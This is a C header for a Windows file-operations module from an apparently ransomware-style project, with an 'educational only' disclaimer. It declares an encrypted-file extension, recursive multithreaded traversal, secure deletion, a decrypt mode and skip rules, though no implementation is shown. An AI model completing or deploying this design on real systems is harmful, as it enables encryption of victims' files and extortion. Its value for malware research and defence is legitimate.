/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE GRAD W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#ifndef FILEOPS_H
#define FILEOPS_H

#include <windows.h>
#include <stdbool.h>

#include "crypto.h"

#define FILEOPS_MAX_PATH        32768
#define FILEOPS_DEFAULT_THREADS 8
#define FILEOPS_IO_CHUNK        (64 * 1024)

#define ENC_EXT_LEN 10
void FopsGetEncExt(char out[ENC_EXT_LEN + 1]);
#define MAX_FPATH   32768
#define MAX_DEPTH   16

typedef enum {
    FILEOPS_FLAG_NONE            = 0,
    FILEOPS_FLAG_RECURSIVE       = 1 << 0,
    FILEOPS_FLAG_DRY_RUN         = 1 << 1,
    FILEOPS_FLAG_NO_DELETE       = 1 << 2,
    FILEOPS_FLAG_SECURE_DELETE   = 1 << 3,
    FILEOPS_FLAG_FOLLOW_SYMLINKS = 1 << 4
} FILEOPS_FLAGS;

typedef struct {
    alignas(8) volatile LONGLONG bytesProcessed;
    alignas(8) volatile LONGLONG filesSucceeded;
    alignas(8) volatile LONGLONG filesFailed;
    DWORD    lastSystemError;
    FILETIME startTime;
} FILEOPS_STATS;

typedef struct {
    WCHAR         extension[16];
    DWORD         threadCount;
    DWORD         ioBufferSize;
    FILEOPS_FLAGS flags;
    CRYPTO_CTX   *crypto_ctx;
    bool        (*pfnShouldSkip)(const WCHAR *path);
    bool          decryptMode;
} FILEOPS_CONFIG;

typedef struct FILEOPS_CTX FILEOPS_CTX;

FILEOPS_CTX *FileOps_CreateContext(const FILEOPS_CONFIG *config);
void         FileOps_TraverseAndQueue(FILEOPS_CTX *ctx, const WCHAR *rootPath);
void         FileOps_WaitForCompletion(FILEOPS_CTX *ctx);
void         FileOps_GetStats(FILEOPS_CTX *ctx, FILEOPS_STATS *outStats);
void         FileOps_DestroyContext(FILEOPS_CTX *ctx);
bool         FileOps_DefaultShouldSkip(const WCHAR *path);

#endif /* FILEOPS_H */
